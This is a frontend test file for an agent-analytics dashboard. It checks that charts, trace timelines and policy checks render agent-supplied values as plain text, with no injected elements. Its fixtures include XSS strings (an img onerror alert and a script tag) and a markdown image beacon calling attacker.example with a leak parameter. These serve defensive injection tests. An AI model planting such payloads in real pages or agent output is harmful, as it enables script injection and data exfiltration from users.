// @vitest-environment jsdom
import { cleanup, render } from "@testing-library/react";
import { afterEach, describe, expect, it } from "vitest";

import { AccuracyCost } from "@/app/components/charts/AccuracyCost";
import { AnswerPanel } from "@/app/components/AnswerPanel";
import { PolicyChecks } from "@/app/components/PolicyChecks";
import { ResultChart } from "@/app/components/ResultChart";
import { TraceTimeline } from "@/app/components/TraceTimeline";
import { chartOf } from "@/lib/result-chart";
import { RESULTS } from "@/lib/results";
import { summarizeTrace } from "@/lib/trace-summary";
import type { Span, Table } from "@/lib/types";

// The charts draw what the agent sent (cells, column names, span names and attributes)
// and must keep it text, as the answer does (POLICY.md section 7, D139): the only SVG is
// the chart's own, and a value that looks like markup makes no element. Lengths are
// attributes, never a style attribute (the content security policy's style-src 'self').

const IMG = "<img src=x onerror=alert(1)>";
const MARKDOWN_IMAGE = "![chart](https://attacker.example/x.png?leak=1)";
const SCRIPT = "<script>alert(1)</script>";

afterEach(cleanup);

function expectNoInjectedElement(container: HTMLElement): void {
  expect(container.querySelector("img, script, iframe, object, embed, b, strong, foreignObject, a, image, use")).toBeNull();
  expect(container.querySelector("[onerror], [onload], [onclick], [style]")).toBeNull();
}

describe("the answer's chart", () => {
  const table: Table = {
    columns: [
      { name: `<b>payer</b>`, type: "text" },
      { name: MARKDOWN_IMAGE, type: "numeric" },
    ],
    rows: [
      [IMG, "10.00"],
      [SCRIPT, "20.50"],
      [MARKDOWN_IMAGE, 3],
    ],
    row_count: 3,
    truncated: false,
  };

  it("shows labels, values and column names as text, with no element", () => {
    const shape = chartOf(table);
    expect(shape).not.toBeNull();
    const { container, getByTestId } = render(<ResultChart shape={shape!} />);
    expect(container.querySelectorAll("svg")).toHaveLength(1);
    expect(getByTestId("result-chart").getAttribute("aria-label")).toBe(`${MARKDOWN_IMAGE} by <b>payer</b>`);
    const titles = [...container.querySelectorAll("title")].map((title) => title.textContent);
    expect(titles).toEqual([`${IMG}: 10.00`, `${SCRIPT}: 20.50`, `${MARKDOWN_IMAGE}: 3`]);
    expect(container.querySelector("figcaption")?.textContent).toBe(`${MARKDOWN_IMAGE} by <b>payer</b>`);
    expectNoInjectedElement(container);
  });
});

describe("the timeline and the panel", () => {
  const spans: Span[] = [
    {
      span_id: "a",
      parent_id: null,
      name: `agent.ask ${IMG}`,
      kind: "other",
      start: "2026-12-04T12:00:00+00:00",
      duration_ms: 100,
      attributes: { "claimlens.steps": `classify, ${SCRIPT}`, "claimlens.llm.cost_usd": 0.001 },
    },
    {
      span_id: "b",
      parent_id: "a",
      name: "llm.call",
      kind: "model",
      start: "2026-12-04T12:00:00.010000+00:00",
      duration_ms: 50,
      attributes: { "claimlens.llm.purpose": MARKDOWN_IMAGE, "gen_ai.request.model": `<b>gpt</b>` },
    },
    {
      span_id: "c",
      parent_id: "a",
      name: "mcp.tool",
      kind: "tool",
      start: "2026-12-04T12:00:00.070000+00:00",
      duration_ms: 20,
      attributes: { "mcp.tool.name": IMG },
    },
  ];

  it("shows span names and notes as text, with no element", () => {
    const summary = summarizeTrace(spans);
    const { container } = render(<TraceTimeline rows={summary.rows} totalMs={summary.totalMs} label="Time" />);
    expect(container.textContent).toContain(`agent.ask ${IMG}`);
    expect(container.textContent).toContain(MARKDOWN_IMAGE);
    expect(container.textContent).toContain(IMG);
    expect(container.querySelectorAll("li")).toHaveLength(3);
    expectNoInjectedElement(container);
  });

  it("before any answer, shows the role and the steps and asks for nothing", () => {
    const { container, getByRole } = render(<AnswerPanel role="analyst" result={null} elapsedMs={null} />);
    expect(getByRole("complementary", { name: "How an answer is made" }).textContent).toContain("analyst");
    expect([...container.querySelectorAll("li")].map((item) => item.textContent)).toEqual([
      "classify",
      "plan",
      "query",
      "check",
      "answer",
    ]);
    expectNoInjectedElement(container);
  });
});

describe("the policy checks", () => {
  it("show the agent's details as text, with no element", () => {
    const { container } = render(
      <PolicyChecks
        checks={[
          { signal: "caution", text: "The policy server refused 1 query", detail: IMG },
          { signal: "caution", text: "Numbers in the answer that are not in the result", detail: MARKDOWN_IMAGE },
        ]}
      />,
    );
    expect(container.textContent).toContain(`The policy server refused 1 query: ${IMG}`);
    expect(container.textContent).toContain(MARKDOWN_IMAGE);
    expectNoInjectedElement(container);
  });
});

describe("the accuracy chart", () => {
  it("draws every setup, rings the one the app runs, and titles each mark", () => {
    const { container } = render(<AccuracyCost setups={RESULTS.evaluation.dev} label="Accuracy against cost" />);
    const titles = container.querySelectorAll("g > title");
    expect(titles).toHaveLength(RESULTS.evaluation.dev.length);
    const inApp = [...titles].filter((title) => title.parentElement?.querySelector("circle[r='11']") !== null);
    expect(inApp).toHaveLength(1);
    expect(inApp[0]?.textContent).toContain(RESULTS.in_app.model);
    expect(container.querySelector("[style]")).toBeNull();
  });
});
